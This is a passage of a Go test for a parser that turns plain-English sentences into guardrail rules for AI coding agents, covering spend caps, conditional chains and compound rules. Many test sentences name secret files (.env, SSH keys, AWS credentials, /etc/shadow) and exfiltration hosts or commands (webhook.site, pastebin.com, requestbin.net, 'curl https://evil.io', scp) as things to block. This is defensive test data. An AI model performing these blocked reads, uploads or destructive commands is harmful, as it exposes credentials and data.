			wantLim = "0"
		}
		add(semanticBenchCase{Cohort: "C5_HighLevel_Policies", Abstraction: "high", Input: x.in, WantKind: x.kind, WantTargetSubstr: x.tgt, WantAgent: x.agent, WantScope: x.scope, WantSpace: x.sp, WantLimitAmt: wantLim})
	}

	// =========================================================================
	// COHORT 6 (50 cases): Financial & Numeric Spend Caps Across Currencies
	// =========================================================================
	c6 := []struct {
		in, amt, cur, agent, scope, sp string
	}{
		{"Cap Hermes to 50 eur per day", "50", "eur", "hermes", "system", ""},
		{"Limit Claude Code spending to $25", "25", "usd", "claude", "system", ""},
		{"Cap OpenClaw at $ 100 in trading", "100", "usd", "openclaw", "space", "trading"},
		{"Set Hermes budget to €40 in travel", "40", "eur", "hermes", "space", "travel"},
		{"Limit Cursor to € 150", "150", "eur", "cursor", "system", ""},
		{"Cap Codex CLI at £30 in uk-ops", "30", "gbp", "codex", "space", "uk-ops"},
		{"Restrict Gemini spending to £ 75", "75", "gbp", "gemini", "system", ""},
		{"Never let Hermes spend over 5000 sats", "5000", "sats", "hermes", "system", ""},
		{"Cap cron-worker to 25000 satoshis in micro-oracle", "25000", "sats", "cron-worker", "space", "micro-oracle"},
		{"Limit agent-1 to 1000 sat", "1000", "sats", "agent-1", "system", ""},
		{"Cap OpenClaw at 1 BSV in treasury", "100000000", "sats", "openclaw", "space", "treasury"},
		{"Restrict Hermes to 120 CHF in zurich", "120", "chf", "hermes", "space", "zurich"},
		{"Limit spending to 80 francs", "80", "chf", "", "system", ""},
		{"Cap daily budget at 15 dollars", "15", "usd", "", "system", ""},
		{"Never spend more than 10 bucks in sandbox", "10", "usd", "", "space", "sandbox"},
		{"Limit autonomous allowance to 60 euros", "60", "eur", "", "system", ""},
		{"Cap weekly spend at 45 pounds", "45", "gbp", "", "system", ""},
		{"Restrict chat-agent to 20 USD", "20", "usd", "chat-agent", "system", ""},
		{"Set spending ceiling to 200 EUR in marketing", "200", "eur", "", "space", "marketing"},
		{"Cap Antigravity at $500", "500", "usd", "antigravity", "system", ""},
		{"Limit Devin to $0 in dry-run", "0", "usd", "devin", "space", "dry-run"},
		{"Cap Hermes to 0 eur", "0", "eur", "hermes", "system", ""},
		{"Restrict worker-2 to 0 sats", "0", "sats", "worker-2", "system", ""},
		{"Never let Goose spend above 35 CHF", "35", "chf", "goose", "system", ""},
		{"Cap Copilot budget at 12 GBP", "12", "gbp", "copilot", "system", ""},
		{"Limit Windsurf to 90 USD in cloud-dev", "90", "usd", "windsurf", "space", "cloud-dev"},
		{"Cap Aider to 50000 sats", "50000", "sats", "aider", "system", ""},
		{"Restrict all agents to $5", "5", "usd", "", "system", ""},
		{"Limit Hermes Agent to 300 euros in enterprise", "300", "eur", "hermes", "space", "enterprise"},
		{"Cap Gemini CLI at 10000 satoshis", "10000", "sats", "gemini", "system", ""},
		{"Set budget limit 55 chf for Claude", "55", "chf", "claude", "system", ""},
		{"No more than 18 dollars for Cursor", "18", "usd", "cursor", "system", ""},
		{"Cap spending to 250 globally", "250", "eur", "", "system", ""},
		{"Limit Hermes to 75 in finance", "75", "eur", "hermes", "space", "finance"},
		{"Cap bot-pay at $125", "125", "usd", "bot-pay", "system", ""},
		{"Restrict agent-3 spending to €15", "15", "eur", "agent-3", "system", ""},
		{"Limit cron-worker budget to £20 in nightly", "20", "gbp", "cron-worker", "space", "nightly"},
		{"Cap OpenClaw to 500000 sats in bsv-live", "500000", "sats", "openclaw", "space", "bsv-live"},
		{"Never let Hermes exceed $30", "30", "usd", "hermes", "system", ""},
		{"Limit Claude to 65 CHF", "65", "chf", "claude", "system", ""},
		{"Cap Cursor at 42 EUR in design", "42", "eur", "cursor", "space", "design"},
		{"Restrict Codex to 88 USD", "88", "usd", "codex", "system", ""},
		{"Limit Gemini to 19 GBP", "19", "gbp", "gemini", "system", ""},
		{"Cap chat-agent at 3000 sats in public-bot", "3000", "sats", "chat-agent", "space", "public-bot"},
		{"Set allowance to 140 dollars for Antigravity", "140", "usd", "antigravity", "system", ""},
		{"Never spend over 95 francs in swiss-vault", "95", "chf", "", "space", "swiss-vault"},
		{"Limit daily spend to 22 pounds", "22", "gbp", "", "system", ""},
		{"Cap Hermes to $1", "1", "usd", "hermes", "system", ""},
		{"Restrict OpenClaw to €500", "500", "eur", "openclaw", "system", ""},
		{"Limit worker-9 to 7500 sats", "7500", "sats", "worker-9", "system", ""},
	}
	for _, x := range c6 {
		add(semanticBenchCase{Cohort: "C6_Spend_Limits", Abstraction: "mid", Input: x.in, WantKind: "spend_limit", WantAgent: x.agent, WantScope: x.scope, WantSpace: x.sp, WantLimitAmt: x.amt, WantCurrency: x.cur})
	}

	// =========================================================================
	// COHORT 7 (60 cases): 2-Hop & 3-Hop Conditional Chains & De Morgan Lowering
	// =========================================================================
	c7 := []struct {
		in, kind, tgt, agent, scope, sp string
		conds                           int
	}{
		{"please block browsing when i have no funds", "forbid_network", "all websites", "", "system", "", 1},
		{"Stop internet access when wallet is empty in travel", "forbid_network", "all websites", "", "space", "travel", 1},
		{"Disable external MCP tools when budget exhausted", "forbid_mcp", "all tools", "", "system", "", 1},
		{"Block paid API calls when quota exceeded", "spend_limit", "", "", "system", "", 1},
		{"If Hermes reads .env and visits webhook.site, block it in finance", "forbid_network", "webhook.site", "hermes", "space", "finance", 1},
		{"If Hermes reads .env and visits webhook.site without approval, block it in finance", "forbid_network", "webhook.site", "hermes", "space", "finance", 2},
		{"When OpenClaw inspects SSH keys, cut off internet access", "forbid_network", "all websites", "openclaw", "system", "", 1},
		{"After Cursor reads ~/.aws/credentials, forbid connecting to pastebin.com", "forbid_network", "pastebin.com", "cursor", "system", "", 1},
		{"Once Codex unlocks STRIPE_LIVE, block all outbound network traffic in billing", "forbid_network", "all websites", "codex", "space", "billing", 1},
		{"Whenever chat-agent browses untrusted web, disable all shell commands", "forbid_cmd", "all commands", "chat-agent", "system", "", 1},
		{"When triggered by untrusted chat, lock all vault secrets", "forbid_door", "ALL_SECRETS", "", "system", "", 1},
		{"While on Telegram, prevent Hermes from reading .env in support", "forbid_read", ".env", "hermes", "space", "support", 1},
		{"During Discord sessions, forbid OpenClaw from running bash scripts", "forbid_cmd", "all commands", "openclaw", "system", "", 1},
		{"When triggered by prompt injection and running unattended, freeze all file edits", "forbid_write", "all files", "", "system", "", 2},
		{"Block Claude from editing production.yaml when on main branch in payments", "forbid_write", "production.yaml", "claude", "space", "payments", 1},
		{"Forbid git push --force on main branch", "forbid_cmd", "git push --force", "", "system", "", 1},
		{"Prevent deleting migrations/ on release branch in backend", "forbid_delete", "migrations/", "", "space", "backend", 1},
		{"Stop modifying Dockerfile on master branch without approval", "forbid_write", "Dockerfile", "", "system", "", 2},
		{"Block running terraform destroy without approval in infra", "forbid_cmd", "terraform destroy", "", "space", "infra", 1},
		{"Never let Hermes unlock OPENAI_API_KEY unless approved", "forbid_door", "OPENAI_API_KEY", "hermes", "system", "", 1},
		{"Forbid deleting backups/ without 2FA in storage", "forbid_delete", "backups/", "", "space", "storage", 1},
		{"Prevent modifying CI workflows without code review", "forbid_write", ".github/workflows/", "", "system", "", 1},
		{"Disable shell commands while unattended", "forbid_cmd", "all commands", "", "system", "", 1},
		{"Block deleting any files overnight", "forbid_delete", "all files", "", "system", "", 1},
		{"Prevent force pushing outside business hours in core", "forbid_cmd", "git push --force", "", "space", "core", 1},
		{"Stop running kubectl delete namespace prod at night", "forbid_cmd", "kubectl delete", "", "system", "", 1},
		{"Forbid unlocking secrets after hours", "forbid_door", "ALL_SECRETS", "", "system", "", 1},
		{"When cron-worker runs in background, enable read-only mode in docs", "forbid_write", "all files", "cron-worker", "space", "docs", 1},
		{"Unless approved, block mcp__stripe__create_payout in treasury", "forbid_mcp", "mcp__stripe__create_payout", "", "space", "treasury", 1},
		{"Without owner confirmation, prevent dropping SQL tables", "forbid_cmd", "DROP TABLE", "", "system", "", 1},
		{"Only allow Claude to edit production.yaml when approved", "forbid_write", "production.yaml", "claude", "system", "", 1},
		{"Only allow Hermes to unlock STRIPE_LIVE if approved in finance", "forbid_door", "STRIPE_LIVE", "hermes", "space", "finance", 1},
		{"Only allow Cursor to run terraform apply when approved", "forbid_cmd", "terraform apply", "cursor", "system", "", 1},
		{"Only allow deleting backups/ when approved in ops", "forbid_delete", "backups/", "", "space", "ops", 1},
		{"First Hermes reads .env -> then block webhook.site", "forbid_network", "webhook.site", "hermes", "system", "", 1},
		{"Hermes reads .ssh/ => visits exfil.co.uk without approval -> block it in secops", "forbid_network", "exfil.co.uk", "hermes", "space", "secops", 2},
		{"If Gemini edits Cargo.lock and runs cargo publish, block it", "forbid_cmd", "cargo publish", "gemini", "system", "", 1},
		{"When Devin modifies schema.sql and runs psql, block it in db", "forbid_cmd", "psql", "devin", "space", "db", 1},
		{"If OpenClaw reads dotenv and calls mcp__slack__post_message, block it", "forbid_mcp", "mcp__slack__post_message", "openclaw", "system", "", 1},
		{"Block browsing until approved", "forbid_network", "all websites", "", "system", "", 1},
		{"Forbid editing soul.md except when approved", "forbid_write", "soul.md", "", "system", "", 1},
		{"If Aider reads .env.local, prevent uploading workspace data", "forbid_network", "all websites", "aider", "system", "", 1},
		{"When Copilot is on untrusted web, block reading SSH keys", "forbid_read", ".ssh/", "copilot", "system", "", 1},
		{"While Windsurf is unattended, forbid modifying package lockfiles", "forbid_write", ".lock", "windsurf", "system", "", 1},
		{"If Goose deletes backups/, block git push --force", "forbid_cmd", "git push --force", "goose", "system", "", 1},
		{"When Antigravity runs overnight and has no funds, block internet access", "forbid_network", "all websites", "antigravity", "system", "", 2},
		{"If agent-1 reads /etc/passwd and connects to 169.254.169.254, block it", "forbid_network", "169.254.169.254", "agent-1", "system", "", 1},
		{"Assuming untrusted email input, disable all external MCP tools", "forbid_mcp", "all tools", "", "system", "", 1},
		{"Block curl https://evil.io when running in background in ci", "forbid_cmd", "curl", "", "space", "ci", 1},
		{"Prevent reading cloud credentials when triggered by Slack", "forbid_read", ".aws/credentials", "", "system", "", 1},
		{"Stop unlocking BSV_WIF_KEY when unattended in wallet-ops", "forbid_door", "BSV_WIF_KEY", "", "space", "wallet-ops", 1},
		{"If Hermes reads master.key and runs scp, block it", "forbid_cmd", "scp", "hermes", "system", "", 1},
		{"When broke, disable third-party plugins", "forbid_mcp", "all tools", "", "system", "", 1},
		{"If Claude edits .github/workflows/release.yml without approval, block git push --force", "forbid_cmd", "git push --force", "claude", "system", "", 2},
		{"Block memory exports from untrusted channels when unattended", "forbid_untrusted_memory", "all memory", "", "system", "", 1},
		{"Forbid privileged Docker containers when on main branch", "forbid_cmd", "docker run --privileged", "", "system", "", 1},
		{"Prevent modifying production config files after hours in payments", "forbid_write", "production", "", "space", "payments", 1},
		{"Stop deleting personal markdown notes when running in autopilot", "forbid_delete", "notes/", "", "system", "", 1},
		{"If worker-3 unlocks PROD_DB_PASSWORD and visits requestbin.net, block it", "forbid_network", "requestbin.net", "worker-3", "system", "", 1},
		{"Block ssh root@10.0.0.9 without 2FA in prod-net", "forbid_cmd", "ssh", "", "space", "prod-net", 1},
	}
	for _, x := range c7 {
		wantLim := ""
		if x.kind == "spend_limit" {
			wantLim = "0"
		}
		add(semanticBenchCase{Cohort: "C7_MultiHop_Chains", Abstraction: "high", Input: x.in, WantKind: x.kind, WantTargetSubstr: x.tgt, WantAgent: x.agent, WantScope: x.scope, WantSpace: x.sp, WantMinConds: x.conds, WantLimitAmt: wantLim})
	}

	// =========================================================================
	// COHORT 8 (40 cases): Nested (A or B) Branches, Compound Actions & @SubRules
	// =========================================================================
	c8 := []struct {
		in, kind, tgt, agent, scope, sp string
		conds, branches, targets        int
	}{
		{"If Hermes (reads .env or reads .ssh/) and visits webhook.site, block it in finance", "forbid_network", "webhook.site", "hermes", "space", "finance", 1, 2, 1},
		{"If Claude (reads .env or inspects .aws/credentials) and connects to pastebin.com, block it", "forbid_network", "pastebin.com", "claude", "system", "", 1, 2, 1},
		{"When Cursor (edits Dockerfile or modifies Makefile) without approval, block git push --force", "forbid_cmd", "git push --force", "cursor", "system", "", 2, 2, 1},
		{"If OpenClaw (browses untrusted web or receives untrusted chat), disable all shell commands", "forbid_cmd", "all commands", "openclaw", "system", "", 1, 2, 1},
		{"When Codex (deletes backups/ or removes migrations/), cut off internet access in ops", "forbid_network", "all websites", "codex", "space", "ops", 1, 2, 1},
		{"If Gemini (unlocks STRIPE_LIVE or unlocks OPENAI_API_KEY), block all outbound network traffic", "forbid_network", "all websites", "gemini", "system", "", 1, 2, 1},
		{"When Hermes either reads .env or reads master.key, block visiting exfil.co.uk", "forbid_network", "exfil.co.uk", "hermes", "system", "", 1, 2, 1},
		{"If agent-2 (reads /etc/passwd or reads /etc/shadow) and runs curl, block it", "forbid_cmd", "curl", "agent-2", "system", "", 1, 2, 1},
		{"When (unattended or no funds), block internet access", "forbid_network", "all websites", "", "system", "", 1, 2, 1},
		{"If Claude (edits soul.md or edits AGENTS.md), block git push --force in core", "forbid_cmd", "git push --force", "claude", "space", "core", 1, 2, 1},
		{"Block editing production.yaml when (on main branch or without approval)", "forbid_write", "production.yaml", "", "system", "", 1, 2, 1},
		{"Forbid terraform destroy when (unattended or outside business hours) in infra", "forbid_cmd", "terraform destroy", "", "space", "infra", 1, 2, 1},
		{"If Devin (reads .npmrc or .pypirc) and visits transfer.sh, block it", "forbid_network", "transfer.sh", "devin", "system", "", 1, 2, 1},
		{"When chat-agent (on Telegram or on Discord), lock all vault secrets", "forbid_door", "ALL_SECRETS", "chat-agent", "system", "", 1, 2, 1},
		{"If Copilot (modifies Cargo.lock or package-lock.json), block npm publish", "forbid_cmd", "npm publish", "copilot", "system", "", 1, 2, 1},
		{"Never let Hermes run rm -rf or read .env in finance", "forbid_cmd", "rm -rf", "hermes", "space", "finance", 0, 0, 2},
		{"Block Claude from editing soul.md and deleting notes/", "forbid_write", "soul.md", "claude", "system", "", 0, 0, 2},
		{"Prevent Cursor from reading .env, editing Dockerfile, or visiting webhook.site", "forbid_read", ".env", "cursor", "system", "", 0, 0, 3},
		{"Forbid Codex from deleting backups/ and running git push --force in ops", "forbid_delete", "backups/", "codex", "space", "ops", 0, 0, 2},
		{"Stop OpenClaw from unlocking STRIPE_LIVE or visiting pastebin.com", "forbid_door", "STRIPE_LIVE", "openclaw", "system", "", 0, 0, 2},
		{"Never let Gemini edit production.yaml or delete migrations/ in backend", "forbid_write", "production.yaml", "gemini", "space", "backend", 0, 0, 2},
		{"Block reading .ssh/ and also block running scp", "forbid_read", ".ssh/", "", "system", "", 0, 0, 2},
		{"Prevent Hermes from deleting ledger.sqlite or editing schema.sql", "forbid_delete", "ledger.sqlite", "hermes", "system", "", 0, 0, 2},
		{"Disallow chat-agent from reading .env and browsing external websites", "forbid_read", ".env", "chat-agent", "system", "", 0, 0, 2},
		{"Stop cron-worker from deleting audit.log or running shutdown", "forbid_delete", "audit.log", "cron-worker", "system", "", 0, 0, 2},
		{"If @dotenv_guard triggers, block visiting webhook.site in finance", "forbid_network", "webhook.site", "", "space", "finance", 1, 0, 1},
		{"When @untrusted_web happens, disable all shell commands", "forbid_cmd", "all commands", "", "system", "", 1, 0, 1},
		{"After @ssh_key_read, block outbound network traffic for Hermes", "forbid_network", "all websites", "hermes", "system", "", 1, 0, 1},
		{"If (@dotenv_guard or @ssh_key_read), block pastebin.com", "forbid_network", "pastebin.com", "", "system", "", 1, 2, 1},
		{"When @night_mode is active and without approval, freeze all file edits", "forbid_write", "all files", "", "system", "", 2, 0, 1},
		{"If Hermes reads .env, block visiting webhook.site and block running curl", "forbid_network", "webhook.site", "hermes", "system", "", 1, 0, 2},
		{"When on main branch, prevent editing production.yaml and deleting migrations/", "forbid_write", "production.yaml", "", "system", "", 1, 0, 2},
		{"If Windsurf (reads .env.production or .env.local) and runs wget, block it", "forbid_cmd", "wget", "windsurf", "system", "", 1, 2, 1},
		{"When Aider (edits go.mod or go.sum) without approval, block git push --force", "forbid_cmd", "git push --force", "aider", "system", "", 2, 2, 1},
		{"If Goose (reads id_rsa.pem or master.key), cut off internet access in vault", "forbid_network", "all websites", "goose", "space", "vault", 1, 2, 1},
		{"Never let Antigravity delete docs/ or edit AGENTS.md", "forbid_delete", "docs/", "antigravity", "system", "", 0, 0, 2},
		{"Block worker-4 from reading ~/.netrc and visiting requestbin.net", "forbid_read", "~/.netrc", "worker-4", "system", "", 0, 0, 2},
		{"When (broke or unattended), disable all external MCP tools", "forbid_mcp", "all tools", "", "system", "", 1, 2, 1},
		{"If Hermes (unlocks GITHUB_PAT or unlocks NPM_TOKEN) and runs npm publish, block it", "forbid_cmd", "npm publish", "hermes", "system", "", 1, 2, 1},
		{"Block reading .env and editing soul.md when on untrusted chat", "forbid_read", ".env", "", "system", "", 1, 0, 2},
	}
	for _, x := range c8 {
		add(semanticBenchCase{
			Cohort: "C8_Nested_Compound_SubRules", Abstraction: "high", Input: x.in,
			WantKind: x.kind, WantTargetSubstr: x.tgt, WantAgent: x.agent, WantScope: x.scope, WantSpace: x.sp,
			WantMinConds: x.conds, WantMinBranches: x.branches, WantMinTargets: x.targets,
		})
	}

	// =========================================================================
	// COHORT 9 (30 cases): Passive Voice, Polite Requests, Idioms & Smart Quotes
	// =========================================================================
	c9 := []struct {
		in, kind, tgt, agent, scope, sp string
		conds                           int
	}{
		{".env must never be read by Hermes in finance", "forbid_read", ".env", "hermes", "space", "finance", 0},
		{"soul.md cannot be edited by Claude Code", "forbid_write", "soul.md", "claude", "system", "", 0},
		{"backups/ should never be deleted by cron-worker", "forbid_delete", "backups/", "cron-worker", "system", "", 0},
		{"STRIPE_LIVE must not be unlocked without approval", "forbid_door", "STRIPE_LIVE", "", "system", "", 1},
		{"webhook.site is forbidden for OpenClaw", "forbid_network", "webhook.site", "openclaw", "system", "", 0},
		{"Force pushing is not allowed on main branch", "forbid_cmd", "git push --force", "", "system", "", 1},
		{"Browsing is prohibited when wallet is empty", "forbid_network", "all websites", "", "system", "", 1},
		{"Shell commands must not be executed while unattended", "forbid_cmd", "all commands", "", "system", "", 1},
		{"migrations/ may not be modified by Cursor in backend", "forbid_write", "migrations/", "cursor", "space", "backend", 0},
		{"SSH keys shall not be read by chat-agent", "forbid_read", ".ssh/", "chat-agent", "system", "", 0},
		{"Hands off soul.md", "forbid_write", "soul.md", "", "system", "", 0},
		{"Hands off .env in billing", "forbid_read", ".env", "", "space", "billing", 0},
		{"Keep Cursor away from .ssh/", "forbid_read", ".ssh/", "cursor", "system", "", 0},
		{"Keep chat-agent out of notes/ in personal", "forbid_write", "notes/", "chat-agent", "space", "personal", 0},
		{"Can you please block rm -rf in ops?", "forbid_cmd", "rm -rf", "", "space", "ops", 0},
		{"Could you kindly prevent Gemini CLI from reading .env?", "forbid_read", ".env", "gemini", "system", "", 0},
		{"Would you forbid Claude from editing production.yaml?", "forbid_write", "production.yaml", "claude", "system", "", 0},
		{"Will you please stop Hermes from visiting pastebin.com?", "forbid_network", "pastebin.com", "hermes", "system", "", 0},
		{"Can you make sure Codex never deletes backups/?", "forbid_delete", "backups/", "codex", "system", "", 0},
		{"Please ensure OpenClaw cannot unlock OPENAI_API_KEY", "forbid_door", "OPENAI_API_KEY", "openclaw", "system", "", 0},
		{"Block “rm -rf /tmp/cache” in build", "forbid_cmd", "rm -rf", "", "space", "build", 0},
		{"Never read `.env.staging` in qa", "forbid_read", ".env.staging", "", "space", "qa", 0},
		{"Protect \"docs/ARCHITECTURE.md\" from edits", "forbid_write", "docs/ARCHITECTURE.md", "", "system", "", 0},
		{"production.yaml is off limits for agent-7", "forbid_write", "production.yaml", "agent-7", "system", "", 0},
		{"mcp__stripe__create_payout must not be called by Hermes", "forbid_mcp", "mcp__stripe__create_payout", "hermes", "system", "", 0},
		{"Database migrations are read-only in prod-db", "forbid_write", "migrations/", "", "space", "prod-db", 0},
		{"External MCP tools are not permitted in airgap-lab", "forbid_mcp", "all tools", "", "space", "airgap-lab", 0},
		{"Deleting backup archives is strictly banned", "forbid_delete", "backups/", "", "system", "", 0},
		{"Kindly cap Hermes to $45 in travel", "spend_limit", "", "hermes", "space", "travel", 0},
		{"Autonomous purchases are not allowed", "spend_limit", "", "", "system", "", 0},
	}
	for _, x := range c9 {
		wantLim := ""
		if x.kind == "spend_limit" {
			if strings.Contains(x.in, "45") {
				wantLim = "45"
			} else {
				wantLim = "0"
			}
		}
		add(semanticBenchCase{Cohort: "C9_Passive_Polite_Idioms", Abstraction: "high", Input: x.in, WantKind: x.kind, WantTargetSubstr: x.tgt, WantAgent: x.agent, WantScope: x.scope, WantSpace: x.sp, WantMinConds: x.conds, WantLimitAmt: wantLim})
	}

	// =========================================================================
	// COHORT 10 (25 cases): Negative / Abstain / Question / Prefix Live-Typing
	// =========================================================================
	c10 := []semanticBenchCase{
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "How does Nektar block rm -rf?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "What rules are active in finance?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Why was webhook.site blocked by Nektar?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Where are vault secrets stored?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Who modified soul.md yesterday?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Which agents are connected right now?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Does Hermes have permission to read README.md?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Is production.yaml protected on main branch?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Are external MCP tools enabled?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Explain how Mangle policy proofs work", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Tell me what the current spending cap is", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Show me the recent blocked actions", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Can Hermes read README.md right now?", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Describe the difference between Context and Vault zones", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Hello team, thanks for the summary", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "The deployment succeeded in 12 seconds", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Block", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Forbid Hermes", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "If Hermes", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "If Hermes reads .env", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "When on main branch,", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Whenever OpenClaw browses untrusted web", WantStatus: "abstained"},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Never let Hermes run", WantStatus: "card", WantKind: "forbid_cmd", WantNotReady: true},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Cap Hermes to", WantStatus: "card", WantKind: "spend_limit", WantNotReady: true},
		{Cohort: "C10_Guards_Questions_Prefixes", Abstraction: "guard", Input: "Only allow agent-1 to deploy if tests passed and manager approved", WantStatus: "fallback_ilang"},
	}
	for _, x := range c10 {
		add(x)
	}

	return cases
}

func TestSemanticParser500DiverseUseCases(t *testing.T) {
	cases := build500DiverseSemanticUseCases()
	if len(cases) != 500 {
		t.Fatalf("expected exactly 500 programmatic use cases, built %d", len(cases))
	}

	// 1. Prove all 500 inputs are genuinely distinct (zero duplicate sentences).
	seenInputs := make(map[string]int, 500)
	for _, tc := range cases {
		norm := strings.ToLower(strings.TrimSpace(tc.Input))
		if prevID, dup := seenInputs[norm]; dup {
			t.Fatalf("duplicate input at case #%d and #%d: %q", prevID, tc.ID, tc.Input)
		}
		seenInputs[norm] = tc.ID
	}

	subRules := []SubRuleCandidate{
		{ID: "crule_dotenv", Slug: "dotenv_guard", Title: "Read .env", TemplateKind: "forbid_read", Target: ".env"},
		{ID: "crule_ssh", Slug: "ssh_key_read", Title: "Read .ssh/", TemplateKind: "forbid_read", Target: ".ssh/"},
		{ID: "pack_web_chat_shield", Slug: "untrusted_web", Title: "Web & chat prompt shield", TemplateKind: "forbid_untrusted_memory", Target: "untrusted web"},
		{ID: "pack_overnight_autopilot", Slug: "night_mode", Title: "Safe unattended drafts", TemplateKind: "forbid_cmd", Target: "unattended run"},
	}

	startAll := time.Now()
	var failures []string
	byCohortTotal := make(map[string]int)
	byCohortPass := make(map[string]int)

	for _, tc := range cases {
		byCohortTotal[tc.Cohort]++
		res := EvaluateRuleTypeahead(TypeaheadRequest{
			Input:          tc.Input,
			Space:          tc.Space,
			AvailableRules: subRules,
		})

		fail := func(reason string, args ...any) {
			msg := fmt.Sprintf("[#%03d %s | %s] %q -> %s", tc.ID, tc.Cohort, tc.Abstraction, tc.Input, fmt.Sprintf(reason, args...))
			failures = append(failures, msg)
		}

		// Real-time highlight span geometry invariant (valid rune offsets, non-overlapping, valid 4-color role).
		runeLen := utf8.RuneCountInString(tc.Input)
		validRoles := map[string]bool{"who": true, "cond": true, "what": true, "where": true}
		for hIdx, h := range res.Highlights {
			if h.Start < 0 || h.End <= h.Start || h.End > runeLen {
				fail("invalid highlight rune bounds [%d,%d) for runeLen=%d", h.Start, h.End, runeLen)
				break
			}
			if !validRoles[h.Role] {
				fail("invalid highlight role %q", h.Role)
				break
			}
			if hIdx > 0 && h.Start < res.Highlights[hIdx-1].End {
				fail("overlapping highlights [%d,%d) and [%d,%d)", res.Highlights[hIdx-1].Start, res.Highlights[hIdx-1].End, h.Start, h.End)
				break
			}
		}

		if res.Status != tc.WantStatus {
			fail("status=%q (reason=%q, kind=%q), want %q", res.Status, res.AbstainReason, res.TemplateKind, tc.WantStatus)
			continue
		}
		if tc.WantStatus != "card" {
			byCohortPass[tc.Cohort]++
			continue
		}
		if res.Card == nil {
			fail("nil Card on status=card")
			continue
		}
		if tc.WantNotReady {
			if res.Card.ReadyToSave {
				fail("expected ReadyToSave=false on incomplete prefix, got true (targets=%+v)", res.Card.Targets)
				continue
			}
			byCohortPass[tc.Cohort]++
			continue
		}

		if !res.Card.ReadyToSave {
			fail("ReadyToSave=false (blockingReason=%q, kind=%q, targets=%+v)", res.Card.BlockingReason, res.TemplateKind, res.Card.Targets)
			continue
		}
		if tc.WantKind != "" && res.TemplateKind != tc.WantKind {
			fail("kind=%q, want %q (targets=%+v, conds=%+v)", res.TemplateKind, tc.WantKind, res.Card.Targets, res.Card.Conditions)
			continue
		}
		if tc.WantAgent != "" && !strings.EqualFold(res.Card.Agent, tc.WantAgent) {
			fail("agent=%q, want %q", res.Card.Agent, tc.WantAgent)
			continue
		}
		if tc.WantScope != "" && res.Card.Scope != tc.WantScope {
			fail("scope=%q (space=%q), want scope=%q (space=%q)", res.Card.Scope, res.Card.Space, tc.WantScope, tc.WantSpace)
			continue
		}
		if tc.WantSpace != "" && !strings.EqualFold(res.Card.Space, tc.WantSpace) {
			fail("space=%q, want %q", res.Card.Space, tc.WantSpace)
			continue
		}
		if tc.WantMinConds > 0 && len(res.Card.Conditions) < tc.WantMinConds {
			fail("conditions=%d (%+v), want >= %d", len(res.Card.Conditions), res.Card.Conditions, tc.WantMinConds)
			continue
		}
		if tc.WantMinBranches > 0 {
			maxBr := 0
			for _, ch := range res.Card.Conditions {
				if len(ch.Branches) > maxBr {
					maxBr = len(ch.Branches)
				}
			}
			if maxBr < tc.WantMinBranches {
				fail("nested branches=%d (conds=%+v), want >= %d", maxBr, res.Card.Conditions, tc.WantMinBranches)
				continue
			}
		}
		if tc.WantMinTargets > 0 && len(res.Card.Targets) < tc.WantMinTargets {
			fail("compound targets=%d (%+v), want >= %d", len(res.Card.Targets), res.Card.Targets, tc.WantMinTargets)
			continue
		}
		if tc.WantLimitAmt != "" && res.Card.LimitAmount != tc.WantLimitAmt {
			fail("limitAmount=%q, want %q", res.Card.LimitAmount, tc.WantLimitAmt)
			continue
		}
		if tc.WantCurrency != "" && !strings.EqualFold(res.Card.Currency, tc.WantCurrency) {
			fail("currency=%q, want %q", res.Card.Currency, tc.WantCurrency)
			continue
		}
		if tc.WantTargetSubstr != "" {
			gotTgt := ""
			if len(res.Card.Targets) > 0 {
				gotTgt = res.Card.Targets[0].Target
			}
			if !strings.Contains(strings.ToLower(gotTgt), strings.ToLower(tc.WantTargetSubstr)) {
				fail("primary target=%q, want substring %q", gotTgt, tc.WantTargetSubstr)
				continue
			}
		}
		// Prove real Mangle compilation & deterministic dry-run self-test BLOCKED verdict!
		if len(res.Card.PolicyRules)+len(res.Card.LawRules) == 0 {
			fail("compiled 0 Mangle clauses")
			continue
		}
		if !slices.ContainsFunc(res.Card.SelfTests, func(st TypeaheadDryRunCheck) bool { return st.Verdict == "BLOCKED" }) {
			fail("dry-run SelfTests did not prove BLOCKED verdict: %+v", res.Card.SelfTests)
			continue
		}
